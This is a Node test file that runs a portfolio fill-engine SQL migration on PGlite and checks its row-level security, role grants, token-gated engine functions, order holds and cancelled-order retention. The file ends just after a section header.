// The paper portfolio's fill engine, its own door (P-2.5, slice S2; supabase/migrations/20261201000002_pf_engine.sql),
// on PGlite with the migration files themselves: the store's, the orders', the two bars', the fills', then this one.
// The engine's read policy lets a row through where the engine's setting is on; its functions set it and put back what
// they found: the policies' role alone sees no row of any account, and pf_selftest as a made-up account still sees
// none; the setting set by hand (a session that runs its own SQL) opens every account's rows, which pf_selftest counts
// and calls not ok, while the account's functions still hand back only their own; pf_fill_work hands back two accounts' working orders and no closed book's; a second hold of
// an order adds nothing; a claim held by one run refuses a second inside four minutes; pf_engine_last hands back when
// and whether ok, nothing else; anon and authenticated get nothing from any of it, and the server's own role reaches
// no row but through the functions. PM A's A12, (a2): a run is one the database woke (monitor_pf_wake, which no API
// role may call, makes a token, keeps its hash and posts it): as the server's role each engine function, with no
// token, another's, a stale one, a spent one or one after the run's end, refuses in fixed words, writes no row and
// hands back no book; the work names books by id, never by e-mail; the file stops whole where an API role may read
// pg_net's queue. A13: a cancelled order stays in the work until 8 days after its cancel. The routes answer on a database with this file as on one without it; the file is
// also applied by a role that may make roles but is no superuser, and by one that may not. No request leaves the
// machine. From sim/sql:  npm test
// To run the routes of an older tree as well (the server of before on the new database):
//   PF_OLD_SHARED=/path/to/that/tree/supabase/functions/_shared node --experimental-strip-types pf-engine.test.cjs
const { PGlite } = require("@electric-sql/pglite");
const fs = require("fs"), path = require("path");
const ROOT = path.join(__dirname, "..", ".."), MIG = path.join(ROOT, "supabase", "migrations"), SHARED = path.join(ROOT, "supabase", "functions", "_shared");
let pass = 0, fail = 0;
const ck = (name, cond, detail) => { if (cond) { pass++; console.log("  ✓ " + name); } else { fail++; console.log("  ✗ " + name + (detail !== undefined ? "  ->  " + JSON.stringify(detail).slice(0, 1500) : "")); } };
const FILE = "20261201000002_pf_engine.sql", FILLS = "20261201000001_pf_fill_log.sql", read = (f) => (fs.existsSync(path.join(MIG, f)) ? fs.readFileSync(path.join(MIG, f), "utf8") : "");
const STORE = read("20261121000001_pf_store.sql"), ORDERS = read("20261124000002_pf_orders.sql"), DAILY = read("20261130000001_pf_bars.sql"), MIN = read("20261130000002_pf_bars_1m.sql"), FILL = read(FILLS), SQL = read(FILE), accounts = read("20261116000001_accounts.sql");
const X = "x@example.com", Y = "y@example.com", BEAT = "pf_engine_beat", SRC = "Yahoo Finance one-minute bars, unofficial", JOB = "pf_fills";
const ENGINE_FNS = ["pf_engine_claim", "pf_engine_last", "pf_engine_mark", "pf_fill_work", "pf_order_hold"], NOT_RUN = /^not a run of the engine$/, READ_BY_ENGINE = ["pf_fill_log", "pf_order_events", "pf_order_log", "pf_portfolios", "pf_settings"];
const HOSTED = `create role anon; create role authenticated; create role service_role bypassrls;
  alter default privileges in schema public grant all on tables to anon, authenticated, service_role;
  alter default privileges in schema public grant all on functions to anon, authenticated, service_role;
  alter default privileges in schema public grant all on sequences to anon, authenticated, service_role;`;
// pg_net and Vault as this check stands them in (PGlite has neither): the wake's post is kept as pg_net keeps it, in
// net.http_request_queue, which no API role may read; the daily function's side reads the token from there, as the
// superuser here, as the function would from its header
const NET = (owner = null) => `create schema net; create schema vault;
  create table vault.decrypted_secrets (name text primary key, decrypted_secret text);
  insert into vault.decrypted_secrets values ('functions_url', 'https://functions.invalid/functions/v1'), ('cron_secret', 'cron-secret-stand-in');
  create table net.http_request_queue (id bigserial primary key, method text not null, url text not null, headers jsonb not null, body bytea, timeout_milliseconds int not null);
  create function net.http_post(url text, body jsonb default '{}'::jsonb, params jsonb default '{}'::jsonb, headers jsonb default '{}'::jsonb, timeout_milliseconds int default 5000) returns bigint
    language sql security definer as $f$ insert into net.http_request_queue (method, url, headers, body, timeout_milliseconds) values ('POST', url, headers, convert_to(body::text, 'UTF8'), timeout_milliseconds) returning id $f$;
  revoke all on all tables in schema net, vault from public;` + (owner ? ` grant usage on schema net, vault to ${owner}; grant select on vault.decrypted_secrets to ${owner}; grant execute on function net.http_post(text, jsonb, jsonb, jsonb, int) to ${owner};` : "");
const two = `insert into accounts (email, pw_hash, pw_salt, pw_iter, status) values ('${X}','h','s',1,'active'), ('${Y}','h','s',1,'active')`;
const refused = async (db, q, v = []) => { try { await db.query(q, v); return null; } catch (e) { return e.message; } };
const as = async (db, role, f) => { await db.exec(`set role ${role}`); try { return await f(); } finally { await db.exec("reset role"); } };
const JSONB = new Set(["p_book", "p_settings", "p_value", "p_order", "p_rows", "p_fills", "p_marks"]), CAST = { p_id: "uuid", p_today: "date", p_effective: "date", p_x: "numeric", p_vol: "numeric", p_version: "int", p_note: "int", p_n: "int", p_from: "date", p_since: "timestamptz", p_run: "uuid", p_session: "date", p_ok: "boolean" };
const rpcOf = (db) => async (fn, args) => {
  const keys = Object.keys(args), vals = keys.map((k) => (JSONB.has(k) ? JSON.stringify(args[k]) : args[k]));
  try { const r = await db.query(`select ${fn}(${keys.map((k, i) => `${k} => $${i + 1}::${JSONB.has(k) ? "jsonb" : CAST[k] ?? "text"}`).join(", ")}) as r`, vals); return { data: r.rows[0].r, error: null }; }
  catch (e) { return { data: null, error: { message: e.message, code: e.code } }; }
};
const held = async (d) => {
  const q = async (sql) => (await d.query(sql)).rows.map((r) => r.x);
  return [
    ...(await q(`select r || ' execute ' || p.oid::regprocedure::text as x from pg_proc p join pg_namespace n on n.oid = p.pronamespace, unnest(array['public','anon','authenticated']) r
      where n.nspname = 'public' and p.proname like 'pf\\_%' and has_function_privilege(r, p.oid, 'execute')`)),
    ...(await q(`select r || ' ' || pv || ' ' || c.relname as x from pg_class c join pg_namespace n on n.oid = c.relnamespace, unnest(array['public','anon','authenticated','service_role']) r, unnest(array['select','insert','update','delete','truncate','references','trigger']) pv
      where n.nspname = 'public' and c.relkind in ('r','p') and (c.relname like 'pf\\_%' or c.relname in ('consent_statements','account_consents')) and has_table_privilege(r, c.oid, pv)`)),
  ]; };
const BOOK = (requestId, name) => ({ requestId, name, kind: "AR", start: "ar-ls-jp", base: "USD", startingNav: 10000000000, fx: null, targetX: 5, targetVol: 5, reference: "MSCI Japan, hedged", blend: null, ladderBase: "guarded", ladder: { cut1: 4, cap1: 50, cut2: 2, cap2: 30, out: 2, cooling: 20, deadline: 1 }, houseMultiple: 1, valuation: "17:00 New York", startedOn: "2026-11-21" });
const SETTINGS = [{ key: "one_long", value: 10, cls: "limit", basis: "default (PM advice: A)" }, { key: "one_short", value: 5, cls: "limit", basis: "default (PM advice: A)" }, { key: "gross", value: 200, cls: "limit", basis: "default (PM advice: A)" }, { key: "exit_long", value: 5, cls: "limit", basis: "default (PM advice: A)" }, { key: "exit_short", value: 3, cls: "limit", basis: "default (PM advice: A)" }];
const BASE = Math.floor(Date.now() / 60e3) * 60 - 7200, M = (k) => BASE + 60 * k, iso = (sec) => new Date(sec * 1000).toISOString();
const DAYS = ["2026-11-19", "2026-11-20", "2026-11-24", "2026-11-25", "2026-11-26"];
const fill = (order, k, qty, more = {}) => ({ order, t: M(k), qty, bar: { o: 2980, h: 2990, l: 2975, c: 2985, v: 50000, at: iso(M(k) + 1260), source: SRC }, rate: 20, kept: true, k: 0.8, days: DAYS, counted: 40000, adtv: 1000000, session: "2026-11-27", ...more });
async function putOrder(db, book, account, n, symbol, side, qty, lot, at, cancelAt) {
  await db.query(`insert into pf_order_log (portfolio_id, n, account, request_id, symbol, venue, ccy, lot, side, size_by, size_value, qty, p_size, p_size_at, p_size_source, sized, at)
    values ($1, $2, $3, $4, $5, $6, $7, $8, $9, 'shares', $10, $10, 100, $11, 'Yahoo Finance, unofficial', '{"capital": 100000000, "rate": 12.5}'::jsonb, $11)`, [book, n, account, `ticket-${book.slice(0, 8)}-${n}`, symbol, symbol.endsWith(".T") ? "TSE" : "NYSE", symbol.endsWith(".T") ? "JPY" : "USD", lot, side, qty, at]);
  await db.query("insert into pf_order_events (portfolio_id, order_n, n, account, kind, by_whom, at) values ($1, $2, 1, $3, 'accepted', 'account', $4)", [book, n, account, at]);
  if (cancelAt) await db.query("insert into pf_order_events (portfolio_id, order_n, n, account, kind, by_whom, at) values ($1, $2, 2, $3, 'cancelled', 'account', $4)", [book, n, account, cancelAt]);
}
const RUN_A = "00000000-0000-4000-8000-00000000000a";   // a token no wake made
/** The wake, as pg_cron calls it (as the database's owner), and the token its post carries, as the daily function reads it */
const wake = async (d) => { await d.query("select monitor_pf_wake()"); return (await d.query("select headers->>'x-pf-run' as r from net.http_request_queue order by id desc limit 1")).rows[0].r; };
/** The wake's own address, set by hand by the database's owner (monitor_pf_wake_to, which no API role may call); never the schedules' functions_url, which the server's role may rewrite through monitor_install_cron */
const WAKE_TO = "https://functions.invalid/functions/v1", ADDR = async (d) => refused(d, "select monitor_pf_wake_to($1)", [WAKE_TO]);
const EXPIRE = async (d, col) => d.query(`update ${BEAT} set ${col} = clock_timestamp() - interval '4 minutes 10 seconds' where job = 'pf_fills'`);

(async () => {
  if (!SQL || !FILL) { ck(`the migration ${FILE} is there, after ${FILLS}`, false); console.log(`\n✗ ${fail} failed, ${pass} passed\n`); process.exit(1); }
  const { sqlStore, sqlEngine, sqlEngineLast, ENGINE_UNREACHED, ENGINE_NOT_RUN } = await import(path.join(SHARED, "pfstore.ts"));
  const db = new PGlite();
  await db.exec(HOSTED); await db.exec(NET()); await db.exec(accounts); await db.exec(STORE); await db.exec(ORDERS); await db.exec(DAILY); await db.exec(MIN); await db.exec(FILL);
  const one = async (q, v = []) => (await db.query(q, v)).rows[0];
  const all = async (q, v = []) => (await db.query(q, v)).rows;
  const count = async (t, where = "true", v = []) => Number((await one(`select count(*) as n from ${t} where ${where}`, v)).n);
  const fnsNow = async () => Object.fromEntries((await all("select p.oid::regprocedure::text as f, md5(p.prosrc) || ' ' || pg_get_userbyid(p.proowner) || ' ' || coalesce(p.proacl::text, '-') || ' ' || p.prosecdef as h from pg_proc p join pg_namespace n on n.oid = p.pronamespace where n.nspname = 'public' order by 1")).map((r) => [r.f, r.h]));
  const colsNow = async () => Object.fromEntries((await all("select table_name || '.' || column_name as k, data_type || ' ' || is_nullable || ' ' || coalesce(column_default, '-') as h from information_schema.columns where table_schema = 'public' order by 1")).map((r) => [r.k, r.h]));
  const trigNow = async () => (await all("select c.relname || '.' || t.tgname as x from pg_trigger t join pg_class c on c.oid = t.tgrelid join pg_namespace n on n.oid = c.relnamespace where n.nspname = 'public' and not t.tgisinternal order by 1")).map((r) => r.x);
  const polNow = async () => Object.fromEntries((await all("select tablename || '.' || policyname as x, cmd || ' ' || array_to_string(roles, ',') || ' ' || coalesce(qual, '-') || ' ' || coalesce(with_check, '-') as h from pg_policies where schemaname = 'public' order by 1")).map((r) => [r.x, r.h]));
  const before = (await one("select pf_selftest() as r")).r, fnsBefore = await fnsNow(), colsBefore = await colsNow(), trigBefore = await trigNow(), polBefore = await polNow();
  let twice = true; try { await db.exec(SQL); await db.exec(SQL); } catch (e) { twice = e.message; }
  ck("the change applies after the store's, the orders', the two bars' and the fills' files, and applies again without an error", twice === true, twice);
  await ADDR(db);

  console.log("\n[one statement, additive, the engine's own read policy, and the walls' look that deploy-server runs]");
  { const bare = SQL.replace(/^\s*--[^\n]*\n/gm, "").trim(), names = fs.readdirSync(MIG).filter((f) => f.endsWith(".sql")).sort();
    ck(`the migration is one statement, a single DO block; its name sorts last, after the fills' file (${names.length} files); and after it no API role holds anything on a table of the store, nor anon or authenticated EXECUTE on a pf_ function`,
      /^do \$pf_engine\$\s/.test(bare) && /\bend \$pf_engine\$;$/.test(bare) && bare.split("$pf_engine$").length === 3 && names[names.length - 1] === FILE && names[names.length - 2] === FILLS && (await held(db)).length === 0, { held: (await held(db)).slice(0, 4), last: names.slice(-3) });
    const cols = (await all(`select column_name as c from information_schema.columns where table_schema = 'public' and table_name = '${BEAT}' order by ordinal_position`)).map((r) => r.c), fks = await count("pg_constraint", `conrelid = '${BEAT}'::regclass and contype = 'f'`);
    ck(`its table holds no account, no portfolio and no order, and of a run's token only its hash: ${cols.join(", ")} (${fks} foreign keys)`, JSON.stringify(cols) === JSON.stringify(["job", "at", "ok", "claim", "claimed_at", "marks", "woken", "woken_at"]) && fks === 0, cols);
    const fnsAfter = await fnsNow(), colsAfter = await colsNow(), trigAfter = await trigNow(), polAfter = await polNow();
    const addedFns = Object.keys(fnsAfter).filter((f) => !(f in fnsBefore)), changedFns = Object.keys(fnsBefore).filter((f) => fnsBefore[f] !== fnsAfter[f]);
    const changedCols = Object.keys(colsBefore).filter((k) => colsBefore[k] !== colsAfter[k]), addedTables = [...new Set(Object.keys(colsAfter).filter((k) => !(k in colsBefore)).map((k) => k.split(".")[0]))];
    const addedPol = Object.keys(polAfter).filter((x) => !(x in polBefore)), changedPol = Object.keys(polBefore).filter((x) => polBefore[x] !== polAfter[x]);
    ck(`it is additive: it adds ${addedFns.join(", ")} and the table ${addedTables.join(", ")}, no trigger, and the policies ${addedPol.join(", ")}; each of the ${Object.keys(fnsBefore).length} functions of before, each of the ${Object.keys(colsBefore).length} columns and each of the ${Object.keys(polBefore).length} policies of before is as it was`,
      JSON.stringify(addedFns) === JSON.stringify(["monitor_pf_wake()", "monitor_pf_wake_to(text)", "pf_engine_claim(text,uuid)", "pf_engine_last(text)", "pf_engine_mark(text,uuid,jsonb,boolean)", "pf_fill_work(uuid,timestamp with time zone)", "pf_order_hold(uuid,uuid,integer,text,date)"]) && changedFns.length === 0 && changedCols.length === 0 && JSON.stringify(addedTables) === JSON.stringify(["monitor_pf_wake_address", BEAT])
      && JSON.stringify(trigAfter) === JSON.stringify(trigBefore) && JSON.stringify(addedPol) === JSON.stringify([`${BEAT}.pf_engine`, ...READ_BY_ENGINE.map((t) => `${t}.pf_engine`)].sort()) && changedPol.length === 0, { addedFns, changedFns, changedCols, addedTables, addedPol, changedPol });
    const pols = await all("select tablename as t, cmd, array_to_string(roles, ',') as r, qual, with_check as w from pg_policies where schemaname = 'public' and policyname = 'pf_engine' order by 1");
    ck(`each of the engine's policies binds the role the policies bind alone and reads the engine's own setting; on the five tables of the books it lets a read through and nothing else, on its own table it lets a row through both ways (${pols.map((p) => `${p.t} ${p.cmd}`).join(", ")})`,
      pols.length === 6 && pols.every((p) => p.r === "monitor_account" && /current_setting\('monitor\.engine'::text, true\) = 'on'::text/.test(p.qual ?? "")) && pols.filter((p) => p.t !== BEAT).every((p) => p.cmd === "SELECT" && p.w === null) && pols.find((p) => p.t === BEAT)?.cmd === "ALL" && /monitor\.engine/.test(pols.find((p) => p.t === BEAT)?.w ?? ""), pols);
    const t = (await one("select pf_selftest() as r")).r, polCount = await count("pg_policies", "schemaname = 'public'");
    ck(`pf_selftest ok after it, its counts read from it and from the one before: ${t.rls} of ${t.tables} tables with row level security (${before.tables} before, one more), a policy for the role on ${t.policies} of them (${polCount} policies in all), ${t.definerOwner} of ${t.functions} functions owned by the role the policies bind (${before.functions} before, five more), ${t.openGrants} privileges held by anon or authenticated, ${t.serviceRoleGrants} by the server's own role, ${t.openFunctions} functions open, ${t.rowsSeen} rows seen as a made-up account`,
      before.ok === true && t.ok === true && t.tables === before.tables + 1 && t.rls === t.tables && t.policies === t.tables && t.functions === before.functions + 5 && t.definerOwner === t.functions && t.openGrants === 0 && t.serviceRoleGrants === 0 && t.sequenceGrants === 0 && t.openFunctions === 0 && t.rowsSeen === 0 && t.rowsThroughPolicies === 0 && before.tables === 11 && before.functions === 26 && polCount === t.tables + 5, { before, t, polCount }); }

  // ---- two accounts' books, as the engine finds them ----
  await db.exec(two);
  const store = sqlStore(rpcOf(db)), E = (run) => sqlEngine(rpcOf(db), run), last = sqlEngineLast(rpcOf(db));
  await db.exec("set role service_role");
  for (const a of [X, Y]) await store.consentAgree(a, 1);
  const bx = (await store.create(X, BOOK("request-0101", "Tokyo L/S"), SETTINGS)).id, bxc = (await store.create(X, BOOK("request-0102", "Closed one"), SETTINGS)).id, by = (await store.create(Y, BOOK("request-0101", "Y's book"), SETTINGS)).id;
  await db.exec("reset role");
  const ACC = iso(M(0) + 10);
  await putOrder(db, bx, X, 1, "7203.T", "buy", 1000, 100, ACC);                    // working, part filled below
  await putOrder(db, bx, X, 2, "7203.T", "buy", 200, 100, ACC);                     // filled whole below
  await putOrder(db, bx, X, 3, "6758.T", "buy", 500, 100, ACC, iso(M(4) + 30));    // cancelled, a stored bar after its cancel minute
  await putOrder(db, bx, X, 4, "9984.T", "buy", 500, 100, ACC, iso(M(4) + 30));    // cancelled, no stored bar after it yet
  await putOrder(db, bx, X, 5, "NVDA", "short", 100, 1, ACC);                       // a short, held below
  await putOrder(db, bxc, X, 1, "7203.T", "buy", 300, 100, ACC);                    // in a book that is closed
  await putOrder(db, by, Y, 1, "7203.T", "buy", 300, 100, ACC);                     // the other account's
  await db.query("update pf_portfolios set status = 'closed' where id = $1", [bxc]);
  const run0 = await wake(db), e0 = E(run0);
  await db.exec("set role service_role");
  const c0 = await e0.claim(JOB);
  await e0.book(bx, [fill(1, 1, 300), fill(2, 1, 200), fill(3, 2, 100)]);
  await db.query("select pf_minbars_put('6758.T', $1, now(), $2::jsonb)", [SRC, JSON.stringify([{ t: M(5), o: 1, h: 1, l: 1, c: 1, v: 1 }])]);
  await db.query("select pf_minbars_put('9984.T', $1, now(), $2::jsonb)", [SRC, JSON.stringify([{ t: M(4), o: 1, h: 1, l: 1, c: 1, v: 1 }])]);
  await db.exec("reset role");

  console.log("\n[the engine's work: every open book's working orders, two accounts, no closed book's; books by id, never by e-mail]");
  { await db.exec("set role service_role");
    const holdA = await e0.hold(bx, 5, "Held: a short fills once its locate and price tests are built.", null), holdB = await e0.hold(bx, 5, "Held: a short fills once its locate and price tests are built.", null), holdC = await e0.hold(bx, 5, "held: another reason", "2026-11-27");
    const work = await e0.work(iso(M(0))), late = await e0.work(iso(M(2)));
    await db.exec("reset role");
    const books = Object.fromEntries(work.map((b) => [b.id, b])), wx = books[bx], wy = books[by], text = JSON.stringify(work);
    ck(`a run the wake made claims the job (${JSON.stringify(c0)}); pf_fill_work hands back the open books with working orders of both accounts (${work.length}), each by its id, and nothing of the closed book (${books[bxc] ? "there" : "not there"}); no book carries its account: no key "account" and no "@" in the work (${/"account"/.test(text) || text.includes("@") ? "there" : "none"})`,
      JSON.stringify(c0) === JSON.stringify({ marks: {} }) && work.length === 2 && !!wx && !!wy && !books[bxc] && !text.includes("Closed one") && !/"account"/.test(text) && !text.includes("@") && work.every((b) => JSON.stringify(Object.keys(b).sort()) === '["base","capital","fills","id","orders","settings","start"]'), work.map((b) => Object.keys(b)));
    const ids = wx.orders.map((o) => o.id), o1 = wx.orders.find((o) => o.id === 1), o3 = wx.orders.find((o) => o.id === 3), o4 = wx.orders.find((o) => o.id === 4), o5 = wx.orders.find((o) => o.id === 5);
    ck(`each book's orders still to work (x: ${ids.join(", ")}): the part filled with its shares filled (${o1?.filled}), both cancelled ones with shares unfilled, the one a stored bar has passed (3: ${o3?.filled} filled, cancelled ${o3?.cancelled ? "at its time" : "-"}) and the one no stored bar has passed (4) (A13: until 8 days after the cancel, so a bar from before it still fills), the held one with its reason (${JSON.stringify(o5?.held?.words)}); not the one filled whole (2); each as accepted (the rate kept ${o1?.sized?.rate}, the sizing price ${o1?.price?.price}, the lot ${o1?.lot})`,
      JSON.stringify(ids) === "[1,3,4,5]" && o1.filled === 300 && o1.qty === 1000 && o1.cancelled === null && o1.held === null && o3.filled === 100 && !!o3.cancelled && o4.filled === 0 && !!o4.cancelled && o5.held.words === "Held: a short fills once its locate and price tests are built." && o5.held.session === null && o1.sized.rate === 12.5 && o1.price.price === 100 && o1.lot === 100 && o1.side === "buy" && o1.symbol === "7203.T" && JSON.stringify(wy.orders.map((o) => o.id)) === "[1]", wx.orders);
    ck(`with its capital (${wx.capital}, the starting NAV) and the rows of the settings A5's blocks read, each with its origin and the day it is in force from (${wx.settings.map((s) => `${s.key} ${s.value}`).join(", ")}; the book's other settings not handed back)`,
      wx.capital === 10000000000 && wx.base === "USD" && JSON.stringify(wx.settings.map((s) => s.key)) === JSON.stringify(["one_long", "one_short", "exit_long", "exit_short"]) && wx.settings.every((s) => s.origin === "creation" && s.effectiveFrom === "2026-11-21") && !JSON.stringify(wx.settings).includes("gross"), wx.settings);
    ck(`and the book's fills from the moment asked in the names it works, the state the engine works from (${wx.fills.map((f) => `order ${f.order} at ${f.t - BASE} s: ${f.qty}`).join("; ")}); from a later moment, the later ones only (${late.find((b) => b.id === bx)?.fills.length})`,
      JSON.stringify(wx.fills.map((f) => [f.order, f.t, f.qty, f.session])) === JSON.stringify([[1, M(1), 300, "2026-11-27"], [2, M(1), 200, "2026-11-27"], [3, M(2), 100, "2026-11-27"]]) && late.find((b) => b.id === bx).fills.length === 1 && wy.fills.length === 0, wx.fills);
    const ev = (await all("select kind, by_whom, account, detail from pf_order_events where portfolio_id = $1 and order_n = 5 order by n", [bx]));
    ck(`one "held" event an order, by the engine, with its words, in the book's own account found from its id (${ev[1]?.account === X}): the first hold adds it (${holdA?.added}), a second of the same reason adds nothing (${holdB?.added}), nor one of another reason (${holdC?.added}, "${holdC?.words}" stands); ${ev.length} events`,
      holdA.added === true && holdB.added === false && holdC.added === false && holdC.words === holdA.words && ev.length === 2 && ev[1].kind === "held" && ev[1].by_whom === "engine" && ev[1].account === X && ev[1].detail.words === holdA.words && !("session" in ev[1].detail), { holdA, holdB, holdC, ev });
    await db.exec("set role service_role");
    const notOpen = [await e0.hold(bx, 2, "held: a reason", null), await e0.hold(bx, 3, "held: a reason", null)];
    const other = [await e0.hold(RUN_A, 1, "held: a reason", null).then(() => "held", (e) => e.message), await e0.hold(bx, 99, "held: a reason", null).then(() => "held", (e) => e.message)];
    const withSession = await e0.hold(by, 1, "held: avg daily volume (60d) not yet known (19 of 20 sessions)", "2026-11-27");
    await db.exec("reset role");
    const said = [await refused(db, "select pf_order_hold($1::uuid, $2::uuid, 1, 'held: a reason', null)", [run0, RUN_A]), await refused(db, "select pf_order_hold($1::uuid, $2::uuid, 1, '', null)", [run0, bx])];
    const yEv = await one("select account from pf_order_events where portfolio_id = $1 and kind = 'held'", [by]);
    ck(`an order filled whole or cancelled is not held (${JSON.stringify(notOpen)}); a book that is not there is refused ("${said[0]}"; the store file in its own words: "${other[0]}"), so is a hold with no reason ("${said[1]}"); a hold may name the session it holds from (${withSession?.session}), and lands in that book's own account (${yEv?.account === Y})`,
      notOpen.every((x) => x === null) && /^No such paper portfolio\.$/.test(said[0] ?? "") && /a hold names its reason/.test(said[1] ?? "") && other.every((m) => m === ENGINE_UNREACHED) && withSession.added === true && withSession.session === "2026-11-27" && yEv?.account === Y
      && (await count("pf_order_events", "kind = 'held'")) === 2, { notOpen, said, other, withSession });
    await db.exec("set role service_role"); const endedOk = await e0.mark(JOB, {}, true); await db.exec("reset role");
    ck(`the run ends with ok (${endedOk})`, endedOk === true);
    // A13: a cancelled order with shares unfilled stays in the work until 8 days after its cancel, then leaves it
    await putOrder(db, bx, X, 6, "6758.T", "buy", 500, 100, iso(Math.floor(Date.now() / 1000) - 9 * 86400), iso(Math.floor(Date.now() / 1000) - 8 * 86400 - 60));   // cancelled 8 days and a minute ago
    await putOrder(db, bx, X, 7, "6758.T", "buy", 500, 100, iso(Math.floor(Date.now() / 1000) - 9 * 86400), iso(Math.floor(Date.now() / 1000) - 8 * 86400 + 120));  // cancelled 2 minutes short of 8 days ago
    const r8 = await wake(db), e8 = E(r8); await db.exec("set role service_role"); await e8.claim(JOB); const w8 = (await e8.work(iso(M(0)))).find((b) => b.id === bx); await e8.mark(JOB, {}, true); await db.exec("reset role");
    ck(`A13: a cancelled order with shares unfilled stays in the work until 8 days after its cancel, a stored bar after its cancel minute or not (the one 2 minutes short of 8 days is there; the one 8 days and a minute after is not: ${w8.orders.map((o) => o.id).join(", ")})`,
      JSON.stringify(w8.orders.map((o) => o.id)) === "[7,1,3,4,5]" && !w8.orders.some((o) => o.id === 6) && w8.orders.some((o) => o.id === 7), w8.orders.map((o) => o.id)); }

  console.log("\n[a run is one the database woke: the token, kept as its hash, spent by the claim (A12, (a2))]");
  { const q = (await one("select url, headers from net.http_request_queue order by id desc limit 1")), tok = q.headers["x-pf-run"], beat = await one(`select row_to_json(b)::text as r, encode(b.claim, 'hex') as c from ${BEAT} b where job = $1`, [JOB]);
    const priv = Object.fromEntries(await Promise.all(["anon", "authenticated", "service_role"].map(async (r) => [r, (await one("select has_function_privilege($1, 'monitor_pf_wake()', 'execute') as x", [r])).x])));
    const asSvc = await as(db, "service_role", () => refused(db, "select monitor_pf_wake()"));
    ck(`the wake posts to daily?job=pf_fills with the cron secret and the run's token in x-pf-run (${q.url.replace(/^.*\/functions\/v1/, "…")}, ${Object.keys(q.headers).sort().join(", ")}); the beat keeps no token, only hashes (the token in the row: ${beat.r.includes(tok) ? "yes" : "no"}); no API role may call the wake (${JSON.stringify(priv)}; as the server's role: "${asSvc}")`,
      /\/daily\?job=pf_fills$/.test(q.url) && q.headers["x-cron-secret"] === "cron-secret-stand-in" && /^[0-9a-f-]{36}$/.test(tok) && !beat.r.includes(tok) && Object.values(priv).every((x) => x === false) && /permission denied for function monitor_pf_wake/.test(asSvc ?? ""), { q, priv, asSvc });
    // each engine function, as the server's role, in each case: no token, another run's (one no wake made, and one an
    // earlier wake made that a later wake replaced), a stale one (a wake's over four minutes, a claim not marked for
    // over four minutes), a spent one (a token that claimed, used to claim again; a run's whose claim the next run took),
    // and one after the run's end. Each refuses in the same words, writes no row and hands back no book.
    const rows = async () => JSON.stringify([await count("pf_fill_log"), await count("pf_order_events"), (await one(`select row_to_json(b)::text as r from ${BEAT} b where job = $1`, [JOB])).r]);
    const fns = (run) => ({ claim: () => sqlEngine(rpcOf(db), run).claim(JOB), work: () => sqlEngine(rpcOf(db), run).work(iso(M(0))), hold: () => sqlEngine(rpcOf(db), run).hold(bx, 1, "held: a reason", null), mark: () => sqlEngine(rpcOf(db), run).mark(JOB, { "7203.T": M(60) }, true), book: () => sqlEngine(rpcOf(db), run).book(bx, [fill(1, 40, 100)]) });
    const direct = (run) => ({ claim: ["select pf_engine_claim($1, $2::uuid) as r", [JOB, run]], work: ["select pf_fill_work($1::uuid, now() - interval '1 day') as r", [run]], hold: ["select pf_order_hold($1::uuid, $2::uuid, 1, 'held: a reason', null) as r", [run, bx]], mark: ["select pf_engine_mark($1, $2::uuid, '{}'::jsonb, true) as r", [JOB, run]], book: ["select pf_fill_book($1::uuid, $2::uuid, $3::jsonb) as r", [run, bx, JSON.stringify([fill(1, 40, 100)])]] });
    const tried = {}; let wrote = [];
    const attempt = async (label, run, which = ["claim", "work", "hold", "mark", "book"]) => {
      for (const k of which) {
        const b4 = await rows(); await db.exec("set role service_role");
        const viaStore = await fns(run)[k]().then((v) => ({ got: v }), (e) => e.message), viaSql = await refused(db, ...direct(run)[k]);
        await db.exec("reset role");
        tried[`${label} ${k}`] = [viaStore, viaSql]; if ((await rows()) !== b4) wrote.push(`${label} ${k}`);
      } };
    await attempt("no token", null);
    await attempt("one no wake made", RUN_A);
    const t1 = await wake(db), t2 = await wake(db);          // t1 replaced by t2 before any claim
    await attempt("an earlier wake's", t1);
    await attempt("a wake's that has not claimed", t2, ["work", "hold", "mark", "book"]);
    await EXPIRE(db, "woken_at"); await attempt("a wake's over four minutes", t2, ["claim"]);
    const t3 = await wake(db); await db.exec("set role service_role"); const c3 = await E(t3).claim(JOB); await db.exec("reset role");
    await attempt("a spent one", t3, ["claim"]);
    await EXPIRE(db, "claimed_at"); await attempt("a claim not marked for over four minutes", t3, ["work", "hold", "mark", "book"]);
    const t4 = await wake(db); await db.exec("set role service_role"); const c4 = await E(t4).claim(JOB); await db.exec("reset role");
    await attempt("a run's whose claim the next run took", t3);
    await db.exec("set role service_role"); const w4 = await E(t4).work(iso(M(0))), b4 = await E(t4).book(bx, [fill(1, 41, 100)]), h4 = await E(t4).hold(by, 1, "held: a reason", null), m4 = await E(t4).mark(JOB, { "7203.T": M(41) }, null), end4 = await E(t4).mark(JOB, {}, true); await db.exec("reset role");
    await attempt("one after the run's end", t4);
    const cases = Object.entries(tried), storeSaid = cases.map(([, v]) => v[0]), sqlSaid = cases.map(([, v]) => v[1]);
    ck(`as the server's role each of the five, with no token, one no wake made, an earlier wake's, a stale one, a spent one, a run's whose claim the next took, and one after the run's end (${cases.length} calls, each through the store's file and straight): every one refused, the database's words always "not a run of the engine" (${[...new Set(sqlSaid)].join(" | ")}), the store's "${[...new Set(storeSaid.map(String))].join(" | ")}" with no store call at all where there is no token; no row written (${wrote.join(", ") || "none"}), no book handed back`,
      cases.length === 35 && sqlSaid.every((m) => NOT_RUN.test(m ?? "")) && storeSaid.every((m) => m === ENGINE_NOT_RUN) && wrote.length === 0 && !cases.some(([, v]) => typeof v[0] === "object"), { wrong: cases.filter(([, v]) => !NOT_RUN.test(v[1] ?? "") || v[0] !== ENGINE_NOT_RUN), wrote });
    ck(`with the wake's own token, claimed, the five work: the claim (${JSON.stringify(c3?.marks ? "marks" : c3)}, then the next wake's ${c4 ? "marks" : c4}), the work (${w4.length} books), a booking (${b4.length} fill), a hold (${h4?.added}), a mark and the end (${m4}, ${end4})`,
      !!c3 && !!c4 && w4.length === 2 && b4.length === 1 && h4?.added === false && m4 === true && end4 === true, { c3, c4, w4: w4.length, b4, h4, m4, end4 });
    const noCall = []; const spy = sqlEngine(async (fn) => { noCall.push(fn); return { data: null, error: null }; }, null);
    for (const f of [() => spy.claim(JOB), () => spy.work(iso(M(0))), () => spy.hold(bx, 1, "w", null), () => spy.mark(JOB, {}, true), () => spy.book(bx, [])]) await f().catch(() => null);
    ck(`the store's file with no token makes no store call (${noCall.length})`, noCall.length === 0, noCall); }

  console.log("\n[the claim, the marks, the beat; pf_engine_last hands back when and whether ok]");
